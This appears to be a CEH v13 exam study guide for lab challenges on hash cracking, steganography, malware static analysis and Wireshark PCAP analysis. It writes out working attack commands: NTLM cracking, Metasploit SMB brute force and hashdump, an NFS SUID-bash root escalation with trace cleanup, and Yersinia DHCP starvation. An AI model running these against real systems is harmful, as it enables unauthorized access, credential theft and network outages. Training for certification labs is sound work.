---
tags:
  - CEH-v13
  - skill-check
  - NTLM-cracking
  - steganography
  - covert-channel
  - malware-analysis
  - PE-analysis
  - ELF-analysis
  - registry-analysis
  - wireshark
  - DHCP-starvation
  - yersinia
  - pcap-analysis
  - DoS
  - DDoS
  - practical-lab
aliases:
  - CEH Skill Check Part 2
  - CEH Practical Exam Part 2
date: 2026-06-26
---

# CEH v13 Skill Check — Part II: System Hacking, Malware & Sniffing

> [!note] Scope
> This skill check covers **Modules 06–10** in a practical scenario format: NTLM hash cracking, steganography, covert channel analysis, PE/ELF malware static analysis, registry/service monitoring, DHCP starvation, and PCAP traffic analysis (sniffing, DoS, DDoS).

---

## Topic Overview

| Topic | Key Tool(s) | Module |
|---|---|---|
| 1–2 | NTLM Hash Cracking | John the Ripper / Hashcat | 06 |
| 3 | Network Password Auditing (SMB) | Metasploit / L0phtCrack | 06 |
| 3b | NFS Privilege Escalation (Linux) | showmount / mount / SUID bash | 06 |
| 4 | Steganography — Text File | SNOW / OpenStego | 06/07 |
| 5 | Steganography — BMP Image | OpenStego / SilentEye / steghide | 06/07 |
| 6 | Covert Channel — IP ID Field | Wireshark / Covert_TCP | 08 |
| 7 | PE Malware Analysis (KERNEL32.dll offset) | PEview / CFF Explorer | 07 |
| 8 | ELF Binary Architecture | `file` / DIE | 07 |
| 9 | Registry Snapshot Comparison | RegShot | 07 |
| 10 | Windows Service Type Query | `sc qc` / services.msc | 07 |
| 11 | DHCP Starvation Transaction ID | Yersinia + Wireshark | 08 |
| 12 | Sniff Session Protocol | Wireshark PCAP analysis | 08 |
| 13 | ICMP Packet ID | Wireshark `icmp` filter | 08 |
| 14 | Plaintext Credential Leak | Wireshark HTTP POST | 08/13 |
| 15 | UDP Data Size | Wireshark UDP inspection | 08 |
| 16 | DoS Attacker IP | Wireshark Statistics | 10 |
| 17 | DDoS Machine Count | Wireshark Endpoints | 10 |

---

## NTLM Hash Cracking

### What is an NTLM Hash?
- **NTLM (NT LAN Manager)** is Windows' legacy authentication hash format
- Stored as: `username:RID:LM_hash:NT_hash:::` in `/etc/passwd`-equivalent dumps
- NT hash is the actual crackable component (MD4 of UTF-16LE password)

### Hash File Format (SAM/secretsdump output)
```
Administrator:500:aad3b435b51404eeaad3b435b51404ee:31d6cfe0d16ae931b73c59d7e0c089c0:::
James:1001:aad3b435b51404eeaad3b435b51404ee:8846f7eaee8fb117ad06bdd830b7586c:::
Jones:1002:aad3b435b51404eeaad3b435b51404ee:e99a18c428cb38d5f260853678922e03:::
```
- `aad3b435b51404eeaad3b435b51404ee` = **empty LM hash** (LM disabled)
- The **4th field** (after 3rd colon) = NT hash to crack

### John the Ripper — NTLM Cracking

```bash
# Single hash file
john --format=NT hashes.txt

# With wordlist (rockyou.txt)
john --format=NT hashes.txt --wordlist=/usr/share/wordlists/rockyou.txt

# Show cracked passwords after john finishes
john --show --format=NT hashes.txt

# Hash file in /root/Documents (typical CEH lab location)
john --format=NT /root/Documents/ntlm_hashes.txt --wordlist=/usr/share/wordlists/rockyou.txt
john --show --format=NT /root/Documents/ntlm_hashes.txt
```

### Hashcat — NTLM Cracking

```bash
# -m 1000 = NTLM mode
hashcat -m 1000 hashes.txt /usr/share/wordlists/rockyou.txt

# Show results
hashcat -m 1000 hashes.txt --show

# With rules for mangling
hashcat -m 1000 hashes.txt wordlist.txt -r /usr/share/hashcat/rules/best64.rule
```

> [!important] Exam Tip
> **John the Ripper** is the preferred CEH exam tool for hash cracking. John auto-detects NT format with `--format=NT`. The hash file in labs is typically in `/root/Documents/` — look for files named `ntlm_hashes.txt` or similar.

### Hash Format Cheatsheet

| Format | Mode Flag | Description |
|---|---|---|
| NTLM / NT | `--format=NT` (John) / `-m 1000` (Hashcat) | Windows NT/NTLM hash |
| NTLMv2 | `--format=netntlmv2` / `-m 5600` | Net-NTLMv2 (capture via Responder) |
| MD5 | `--format=raw-md5` / `-m 0` | Raw MD5 |
| SHA-1 | `--format=raw-sha1` / `-m 100` | Raw SHA-1 |
| bcrypt | `--format=bcrypt` / `-m 3200` | bcrypt |

---

## Network Password Auditing

### SMB Password Audit with Metasploit

```bash
msfconsole -q

# SMB login brute force scanner
use auxiliary/scanner/smb/smb_login
set RHOSTS [target_IP]
set SMBUser Administrator
set PASS_FILE /usr/share/wordlists/rockyou.txt
# Or use USERPASS_FILE for combined list
set VERBOSE false
run
```

### L0phtCrack (Windows, Challenge 3)
- GUI tool; imports SAM from local/remote machine or from file
- Supports dictionary attack, brute force, hybrid attack
- Credential hint: `Administrator/CSCPa$$` → use this to authenticate to the target server and pull the SAM, then crack user "Adam"

```bash
# Metasploit — dump SAM remotely with credentials
use post/windows/gather/hashdump
set SESSION [active_session]
run
# Then crack the dumped hashes with John
```

---

## NFS Privilege Escalation (Linux)

### Concept
**NFS (Network File System)** shares can be exploited for privilege escalation when the export is configured with `no_root_squash`. The technique copies `/bin/bash` to a world-writable NFS share and sets the **SUID bit** — when executed on the victim machine, bash runs with the file owner's privileges (root).

### Prerequisite: Find Exported Shares

```bash
# On Attacker — check what the target exports
showmount -e [target_IP]
# Output: /home  *(rw,sync,no_root_squash)
#                                ↑ This option makes the attack possible
```

**`no_root_squash`** = NFS maps client root → server root (dangerous). Normal behavior maps root → nobody (squashed).

### Attack Steps — Attacker Machine

```bash
# Step 1: Create mount point
mkdir /tmp/nfs

# Step 2: Mount the exported share
sudo mount -t nfs [target_IP]:/home /tmp/nfs

# Step 3: Copy bash into the share
sudo cp /bin/bash /tmp/nfs/

# Step 4: Set the SUID bit
sudo chmod +s /tmp/nfs/bash
# +s on a root-owned binary = runs as root regardless of who executes it
```

### Step 5 — Victim Machine (low-privileged user)

```bash
# SSH in as low-privileged user
ssh ubuntu@[target_IP]

# Navigate to shared home directory
cd /home

# Execute bash with -p (preserve SUID effective UID)
./bash -p
# -p flag = privileged mode — bash 4+ drops SUID by default; -p prevents that

# Now operating as root:
cat /root/rootflag.txt
cat /rootflag.txt
```

> [!important] Key Technical Facts
> - SUID bit = binary runs with **owner's UID** (root) rather than the executor's UID
> - `./bash -p` is required — without `-p`, modern bash drops the effective UID as a security measure
> - Detection: `find / -perm -4000 -type f` would find the SUID bash; clean up after escalation

> [!warning] Cleanup After Escalation
> Remove the SUID bash from the NFS share: `rm /tmp/nfs/bash`. The SUID binary is forensically obvious.

---

## Steganography

### Text File Steganography — SNOW

**SNOW** hides data in whitespace characters (spaces and tabs) at the end of text lines. The recipient needs the same tool to extract.

```bash
# Extract hidden message from text file (no password)
snow -C Confidential.txt

# Extract with password
snow -C -p "password" Confidential.txt

# Hide message (for reference)
snow -C -m "secret" -p "password" original.txt output.txt
```

> [!important] Exam Tip
> For **text file steganography** in CEH labs, the tool is almost always **SNOW** (whitespace steganography). The `.txt` extension and "hidden information" phrasing are the giveaway.

### Image Steganography — OpenStego

**OpenStego** embeds data within image pixels (LSB — Least Significant Bit technique).

```bash
# Extract hidden data from image (GUI preferred in labs)
# Command line:
openstego extract -sf vacation.bmp -op /tmp/output/

# Or via GUI:
# OpenStego → Extract Data → Input: vacation.bmp → Output Folder: Desktop
```

### SilentEye (Windows alternative)

- GUI tool for Windows
- Open image → Decode tab → select image → decode
- Supports BMP, JPG, WAV

### steghide (Linux)

```bash
# Extract from image (may need passphrase)
steghide extract -sf vacation.bmp

# Check what's embedded
steghide info vacation.bmp
```

> [!note] Steganography Tool Selection
> | File Type | Tool | Platform |
> |---|---|---|
> | `.txt` (whitespace) | SNOW | Linux/Windows |
> | `.bmp`, `.jpg` | OpenStego | Cross-platform |
> | `.bmp`, `.jpg`, `.wav` | steghide | Linux |
> | `.bmp`, `.jpg`, `.wav` | SilentEye | Windows |
> | `.png` | zsteg | Linux |

---

## Covert Channel Analysis — Covert_TCP

### What is Covert_TCP?
- **Covert_TCP** manipulates the TCP/IP header to transmit data covertly
- Can hide data in: **IP ID field**, TCP sequence number, or TCP ACK field
- Sends **one byte per packet** — each packet carries one character of the message
- Challenge 6 uses the **IP ID field** method

### Wireshark Analysis for Covert_TCP (IP ID field)

```
# Wireshark filter to isolate the session:
ip.src == [sender_IP] && ip.dst == [receiver_IP]

# Focus on the IP Identification field
# Each packet's IP ID = ASCII value of one character in the message
```

**Steps to reconstruct the hidden message:**
1. Open `Capture.pcapng` in Wireshark
2. Filter by source → destination IP pair used in the session
3. Sort by packet number (time order)
4. For each packet, view: **Internet Protocol → Identification** field
5. Convert each IP ID decimal value → ASCII character
6. Concatenate characters in order = the hidden message

> [!important] Key Concept
> In Covert_TCP IP ID mode: `IP Identification field value (decimal) = ASCII code of the character`. Example: IP ID `0x0048` = decimal 72 = ASCII 'H'.

### Wireshark Quick Navigation

```
# Statistics → Conversations → IPv4 = find active sessions
# Right-click → Apply as Filter → Selected
# Then: IP ID values in ascending time order = message bytes
```

---

## Malware Analysis — PE File Analysis

### PE (Portable Executable) Format Basics
- Windows executables (`.exe`, `.dll`) use **PE format**
- Structure: DOS Header → PE Header → Section Table → Sections
- **Sections**: `.text` (code), `.data` (variables), `.rdata` (read-only data), `.idata` (imports), `.rsrc` (resources)
- **Import Directory** lists all DLLs the binary depends on (e.g., KERNEL32.dll, USER32.dll)

### PEview — Finding KERNEL32.dll File Position

**PEview** is the CEH standard tool for PE header inspection.

Steps to find `KERNEL32.dll` File Position (file offset, not virtual address):
1. Open `face.exe` in PEview
2. Navigate: `SECTION .idata` → `IMPORT Name Table` or `IMPORT Directory TABLE`
3. Find `KERNEL32.dll` entry
4. Look at the **File Offset** column (not RVA/Virtual Address)
5. The answer format `AANN` = e.g., `3C00` (hex file position, exclude leading zeros)

```
PEview tree navigation:
face.exe
├── IMAGE_DOS_HEADER
├── MS-DOS Stub Program  
├── IMAGE_NT_HEADERS
│   ├── IMAGE_FILE_HEADER
│   └── IMAGE_OPTIONAL_HEADER
├── IMAGE_SECTION_HEADER .text
├── IMAGE_SECTION_HEADER .rdata
├── IMAGE_SECTION_HEADER .data
├── IMAGE_SECTION_HEADER .idata    ← Import table is here
│   ├── IMPORT_DIRECTORY_TABLE     ← Lists each DLL
│   │   ├── KERNEL32.dll           ← Find this entry
│   │   └── ...
```

> [!important] Exam Tip
> "File pos" = **file offset** in the raw binary file (not the RVA/Virtual Address). In PEview, this is the leftmost hex column. Exclude leading zeros as the hint says.

### CFF Explorer (Alternative to PEview)

```
CFF Explorer → Import Adder / Import Directory
→ Find KERNEL32.dll → Offset column = File Position
```

### BinText — String Extraction from PE Binaries

**BinText** (by Foundstone/McAfee) is a GUI tool that extracts all readable ASCII and Unicode strings from a binary file. Unlike **PEview** (which parses PE header structures), BinText scans the raw binary for printable character sequences.

**CEH use case:** Locating "KERNEL32.dll" as a text string within a PE binary file — useful when the question asks for the file position of the DLL name text, not the import directory entry.

```
Steps in BinText:
1. Launch BinText
2. File → Browse → select face.exe (or target PE binary)
3. Click "Go" to scan the entire binary
4. In the results list, search/scroll for "KERNEL32"
5. Note the "File Pos" column — hexadecimal offset in the raw file
```

**BinText vs PEview vs Strings:**

| Tool | Method | Best For |
|---|---|---|
| **PEview** | Parses PE header structures | Import directory — File Offset of DLL entry in .idata section |
| **BinText** | Raw binary text scan | Quick text search; finds readable strings anywhere in binary |
| **`strings`** (Linux) | CLI string extraction | `strings malware.exe \| grep KERNEL32` |

> [!note] BinText Answer Format
> The answer format `AANN` (e.g., `3C00`) comes from BinText's "File Pos" column — always shown as hex. Exclude leading zeros as specified. Both BinText and PEview can yield this answer; BinText is faster for text searches.

### DIE (Detect-It-Easy) — Packer/Compiler Detection

```bash
# Linux command line
die face.exe

# GUI: drag and drop → shows compiler, packer, architecture
```

---

## Malware Analysis — ELF Binary Analysis

### ELF (Executable and Linkable Format)
- Linux/Unix executables use **ELF format**
- Magic bytes: `\x7fELF` (first 4 bytes)
- Architecture stored in **ELF header** (e_machine field)

### Finding CPU Architecture

```bash
# Most reliable: file command
file Sample-ELF
# Output examples:
# ELF 64-bit LSB executable, x86-64, version 1 (SYSV)...
# ELF 32-bit LSB executable, ARM, EABI5 version 1 (SYSV)...
# ELF 64-bit LSB executable, MIPS, MIPS64 rel2 version 1 (SYSV)...
# ELF 32-bit MSB executable, PowerPC or cisco 4500...

# readelf for full header detail
readelf -h Sample-ELF | grep Machine

# DIE (Detect-It-Easy) — GUI option
die Sample-ELF
```

### Common ELF Architecture Strings

| Architecture | `file` output | Format |
|---|---|---|
| Intel 64-bit | `x86-64` | `x86-64` |
| Intel 32-bit | `Intel 80386` | `INTEL80` |
| ARM 32-bit | `ARM` | `ARM` |
| ARM 64-bit | `ARM aarch64` | `AARCH64` |
| MIPS | `MIPS` | `MIPS` |
| PowerPC | `PowerPC` | `POWRPC` |

> [!important] Exam Tip
> The answer format `AAAAANN` suggests something like `x86-64` or `AARCH64` or `MIPS64`. Always use the `file` command first — it's the fastest and most reliable.

---

## Dynamic Analysis — Registry Snapshot Comparison

### RegShot — Registry Baselining

**RegShot** captures two snapshots of the Windows registry and compares them to find changes.

```
Steps:
1. Open RegShot
2. Click "1st shot" → "Shot and Save" → baseline captured
3. Execute the malware / let it run briefly
4. Click "2nd shot" → "Shot and Save"
5. Click "Compare" → HTML/text report shows:
   - Keys Added
   - Keys Deleted
   - Keys Modified
   - Values Added
   - Values Deleted
   - Values Modified
```

**Challenge 9: Driver Packages Registry**
- Look for changes under:
  `HKLM\SYSTEM\CurrentControlSet\Control\Class\{4d36e97b-e325-11ce-bfc1-08002be10318}`
  (Driver packages key path)
- Or: `HKLM\SOFTWARE\Microsoft\Windows\CurrentVersion\DIFxApp`
- Answer: Yes/No based on whether RegShot comparison shows modifications

> [!note] Key Registry Paths for Malware Analysis
> | Path | What it tracks |
> |---|---|
> | `HKLM\SOFTWARE\Microsoft\Windows\CurrentVersion\Run` | Autorun entries |
> | `HKLM\SYSTEM\CurrentControlSet\Services` | Services |
> | `HKLM\SYSTEM\CurrentControlSet\Control\Class` | Device drivers |
> | `HKCU\Software\Microsoft\Windows\CurrentVersion\Run` | Per-user autorun |

---

## Windows Service Monitoring

### Querying Service Configuration

```cmd
# Query service by display name or service name
sc qc afunix

# Output includes:
# SERVICE_NAME: afunix
# TYPE               : 1  KERNEL_DRIVER
# START_TYPE         : 3  DEMAND_START
# ...
# DISPLAY_NAME       : afunix
```

### Service Types

| Type Code | Name | Description |
|---|---|---|
| `1` | `kernel` | Kernel driver |
| `2` | `share` | Win32 shared-process service |
| `4` | `own` | Win32 own-process service |
| `16` | `own` | Win32 own-process (decimal 0x10) |
| `32` | `share` | Win32 share-process (decimal 0x20) |

```cmd
# List all services with types
sc query type= all

# Using PowerShell
Get-Service -DisplayName "afunix" | Select-Object *

# Process Monitor → filter by "afunix" for runtime monitoring
```

> [!important] Exam Tip
> Challenge 10 asks for service type of display name "afunix" in format `aaaaaa`. "afunix" is the **Windows Advanced Unix Socket driver** — its service type is `kernel`. Use `sc qc afunix` and read the `TYPE` field.

---

## DHCP Starvation Attack — Yersinia

### Attack Mechanics
- **DHCP Starvation** exhausts the DHCP server's IP pool by flooding fake DHCP Discover packets with spoofed MAC addresses
- Each Discover packet has a unique **Transaction ID (xid)** — randomly generated
- Result: legitimate clients cannot obtain IP addresses (DoS)

### Performing DHCP Starvation

```bash
# Launch Yersinia interactive mode
yersinia -I

# In the UI:
# Press F2 → select DHCP protocol
# Press x → attack menu
# Select option 1 → DHCP starvation (send DISCOVER packets)
# Attack begins flooding the network
```

### Analyzing DHCP Traffic in Wireshark

```
# Wireshark filter for DHCP:
bootp
# or
bootp.type == 1        # DHCP Discover (Message Type = 1)
# or
bootp.option.type == 53 && bootp.option.value == 01   # DHCP Discover

# To find Transaction ID:
# Expand: Bootstrap Protocol (Discover) → Transaction ID
# Value appears as: 0x1a44b57e (example)
```

**DHCP Message Types:**
| Type | Code | Direction |
|---|---|---|
| DHCP Discover | 1 | Client → Broadcast |
| DHCP Offer | 2 | Server → Client |
| DHCP Request | 3 | Client → Broadcast |
| DHCP ACK | 5 | Server → Client |
| DHCP NAK | 6 | Server → Client (pool exhausted) |

> [!important] Exam Tip
> Challenge 11 asks for the **Transaction ID** of DHCP Discover packets. Filter in Wireshark with `bootp`, find any DHCP Discover, expand the Bootstrap Protocol section, and read the **Transaction ID** field. Format `NaNNNaNNNN` suggests something like `1a3b5c7890`.

---

## PCAP Traffic Analysis — Wireshark

### Essential Wireshark Filters

```
# Protocol filters
arp                         # ARP traffic
icmp                        # ICMP (ping) traffic
udp                         # UDP traffic
tcp                         # TCP traffic
http                        # HTTP (unencrypted web)
ftp                         # FTP control channel
bootp / dhcp                # DHCP traffic
dns                         # DNS queries

# HTTP credential hunting
http.request.method == "POST"          # POST requests (login forms)
http contains "password"               # Any HTTP containing "password"
http contains "username"               # Username fields

# Filter by IP
ip.addr == 192.168.1.1
ip.src == 192.168.1.1
ip.dst == 192.168.1.1

# Protocol + IP combo
icmp && ip.src == 10.10.1.22

# ICMP specific
icmp.type == 8                        # Echo request (ping)
icmp.type == 0                        # Echo reply

# UDP by port
udp.port == 53                        # DNS over UDP
```

### Challenge 12 — Identifying Sniffing Protocol

```
# Open sniffsession.pcap
# Likely scenarios:
# If dominant traffic = ARP requests from one host → ARP Poisoning
# If dominant traffic = FTP without TLS → FTP (cleartext sniffing)
# Statistics → Protocol Hierarchy → sorted by % shows dominant protocol

# Wireshark: Statistics → Protocol Hierarchy
```

Common sniffing attack protocols captured in CEH labs:
- **ARP** = ARP poisoning MITM (most common answer in CEH)
- **FTP** = plaintext credential sniffing
- **HTTP** = cleartext web credential interception

### Challenge 13 — ICMP Packet ID

```
# Open webtraffic.pcapng
# Filter: icmp
# Find the ICMP packet
# The "packet ID" = Wireshark frame number (leftmost column)
# Or the IP Identification field value
# Answer format NaaaNN suggests: e.g., 1abc23 — likely Wireshark frame/packet number
```

> [!note] "Packet ID" Ambiguity
> In CEH labs, "packet's id" can mean:
> 1. **Wireshark frame number** (No. column, e.g., frame 42) — most common interpretation
> 2. **ICMP Identifier** — visible in the **Info column** of Wireshark (e.g., `Echo (ping) request  id=0x0001`). This is the ICMP header's Identifier field.
>
> When the answer format is `NaaaNN` (e.g., `1abc23`), look in the **Info column** of the ICMP packet for the identifier/id value displayed there. The frame number is a simpler integer. Context determines which is asked.

### Challenge 14 — Plaintext Credential Extraction

```
# Open movies.pcap
# Step 1: Filter by HTTP POST
http.request.method == "POST"

# Step 2: Right-click the POST packet → Follow → HTTP Stream
# Credentials appear in plaintext in the stream

# Step 3: Look for:
# username=Vivek&password=password123
# Or Authorization: Basic base64string (decode with CyberChef)

# Alternative: Edit → Find Packet → String → search "password"
```

> [!warning] Note for Part 3
> The credentials from movies.pcap challenge **carry forward** into Skill Check Part 3 for web application login testing. Note them carefully.

### Challenge 15 — UDP Data Size

```
# Open CustomUDP.pcapng
# Filter: udp
# Find the custom UDP packet
# Expand: User Datagram Protocol
#   Source Port: ...
#   Destination Port: ...
#   Length: XX            ← Total UDP segment (header + data)
#   Checksum: ...
# Data Size = Length - 8 (subtract 8-byte UDP header)
# Or: expand Data field → view byte count directly
```

**UDP Header Structure:**
```
| Source Port (2 bytes) | Destination Port (2 bytes) |
| Length (2 bytes)      | Checksum (2 bytes)         |
| Data (variable)       |
```
- UDP **Length field** = header (8 bytes) + data payload
- **Data size** = Length value − 8

---

## DoS/DDoS Traffic Analysis

### Challenge 16 — DoS Attacker IP

```
# Open DoS.pcapng in Wireshark
# Method 1: Statistics → Endpoints → IPv4
#   Sort by "Packets" column (highest first)
#   The IP with overwhelmingly most packets = attacker

# Method 2: Statistics → Conversations → IPv4
#   Sort by "Packets A→B" to find dominant flow

# Method 3: Wireshark colorized display
#   TCP SYN flood: many SYN packets, no SYN-ACK response
#   UDP flood: high volume UDP to same destination
#   Filter: ip.src == [suspected_attacker] to confirm volume
```

**Common DoS attack signatures in Wireshark:**

| Attack Type | Wireshark Indicator |
|---|---|
| SYN Flood | Many TCP SYN packets from single source, no ACK |
| UDP Flood | High-volume UDP from single source |
| ICMP Flood | High-volume ICMP Echo Requests from single source |
| HTTP Flood | Many HTTP GET/POST requests to same destination |
| Slowloris | Many incomplete HTTP headers, long connection holds |

### Challenge 17 — DDoS Attack Machine Count

```
# Open DDoS.pcapng in Wireshark
# Statistics → Endpoints → IPv4
# Count the number of source IPs sending traffic to the victim
# All attacking sources = number of "bots" in the DDoS botnet

# Alternative: Statistics → Conversations → IPv4
# Filter to only show traffic to the victim IP:
ip.dst == [victim_IP]
# Then Statistics → Endpoints → IPv4 (with display filter applied)
# Count unique source IPs

# Answer format: N (single digit) — typical CEH lab answer is 3–9 machines
```

> [!important] Exam Tip
> For **DoS vs DDoS distinction**: DoS = single attacker IP; DDoS = multiple source IPs all targeting the same victim. In Wireshark, Statistics → Endpoints gives you the exact count.

---

## Wireshark Statistics Menu — Quick Reference

| Menu Path | Purpose |
|---|---|
| Statistics → Protocol Hierarchy | % breakdown of all protocols — find dominant protocol |
| Statistics → Conversations → IPv4 | All IP-pair conversations with packet/byte counts |
| Statistics → Endpoints → IPv4 | All unique IPs with total traffic volume |
| Statistics → I/O Graphs | Traffic rate over time — find flood spikes |
| Statistics → HTTP → Requests | HTTP URI/method breakdown |
| Analyze → Follow → TCP/HTTP/UDP Stream | Reconstruct full conversation in plaintext |
| Edit → Find Packet → String | Search packet content for keywords |

---

## Exam Cheatsheet

### Hash Cracking

| Scenario | Command |
|---|---|
| Crack NTLM with John | `john --format=NT hashes.txt --wordlist=rockyou.txt` |
| Show John results | `john --show --format=NT hashes.txt` |
| Hashcat NTLM (-m 1000) | `hashcat -m 1000 hashes.txt wordlist.txt` |
| NTLM hash field | 4th colon-separated field in secretsdump format |

### Steganography

| File Type | Tool | Command |
|---|---|---|
| `.txt` (whitespace) | SNOW | `snow -C file.txt` |
| `.bmp` / `.jpg` (LSB) | OpenStego | GUI: Extract Data tab |
| `.bmp` / `.jpg` | steghide | `steghide extract -sf image.bmp` |
| `.bmp` / `.jpg` / `.wav` | SilentEye | Windows GUI |

### Malware Analysis

| Task | Tool | Key Step |
|---|---|---|
| Find KERNEL32.dll file offset | PEview | SECTION .idata → IMPORT DIRECTORY → File Offset column |
| Find KERNEL32.dll text position (alt) | BinText | File → Browse → Scan → search "KERNEL32" → File Pos column |
| ELF CPU architecture | `file Sample-ELF` | Read "Machine" field in output |
| ELF architecture (verbose) | `readelf -h Sample-ELF` | `grep Machine` |
| Packer/compiler detection | DIE (Detect-It-Easy) | Drag & drop — instant result |
| Registry comparison | RegShot | 1st shot → malware runs → 2nd shot → Compare |
| Service type query | `sc qc [service_name]` | Read `TYPE` field |

### Covert Channel

| Channel | How to find in Wireshark |
|---|---|
| IP ID field (Covert_TCP) | Filter by IP pair → inspect `IP → Identification` field per packet |
| Message reconstruction | IP ID (decimal) → ASCII character → concatenate |

### DHCP Starvation

| Step | Action |
|---|---|
| Launch attack | Yersinia → F2 (DHCP) → x (attacks) → 1 (starvation) |
| View in Wireshark | Filter: `bootp` or `bootp.type == 1` |
| Find Transaction ID | Expand: Bootstrap Protocol → Transaction ID field |

### PCAP Analysis Quick Filters

| Challenge | Wireshark Filter / Menu |
|---|---|
| Sniffing protocol | Statistics → Protocol Hierarchy |
| ICMP packet ID (frame#) | `icmp` → note frame number in No. column |
| Plaintext credentials | `http.request.method == "POST"` → Follow HTTP Stream |
| UDP data size | `udp` → expand UDP header → Length − 8 = data bytes |
| DoS attacker IP | Statistics → Endpoints → IPv4 → sort by Packets |
| DDoS machine count | Statistics → Endpoints → IPv4 → count unique source IPs |

### Critical Distinctions

| Concept | Answer |
|---|---|
| DoS vs DDoS | DoS = 1 attacker; DDoS = multiple sources (botnet) |
| "Packet ID" in Wireshark | Usually = frame number (No. column), not IP ID field |
| UDP data size | Length field value MINUS 8 bytes (header overhead) |
| Covert_TCP IP ID | Each IP Identification value = ASCII byte of hidden message |
| SNOW steganography | Hides in trailing whitespace (spaces/tabs), invisible to text editors |
| PE "File pos" | Raw file offset (hex), NOT the RVA/Virtual Address |
| afunix service type | `kernel` (kernel-mode driver, Windows Advanced Unix Socket) |
| RegShot "Driver packages changed" | Check HKLM\SYSTEM\CurrentControlSet\Control\Class changes |
| NFS privesc key option | `no_root_squash` on export = client root maps to server root → SUID bash works |
| `./bash -p` | `-p` = preserve SUID effective UID; bash 4+ drops SUID without this flag |
| showmount reveals NFS shares | `showmount -e [IP]` = lists exported directories and their permissions |
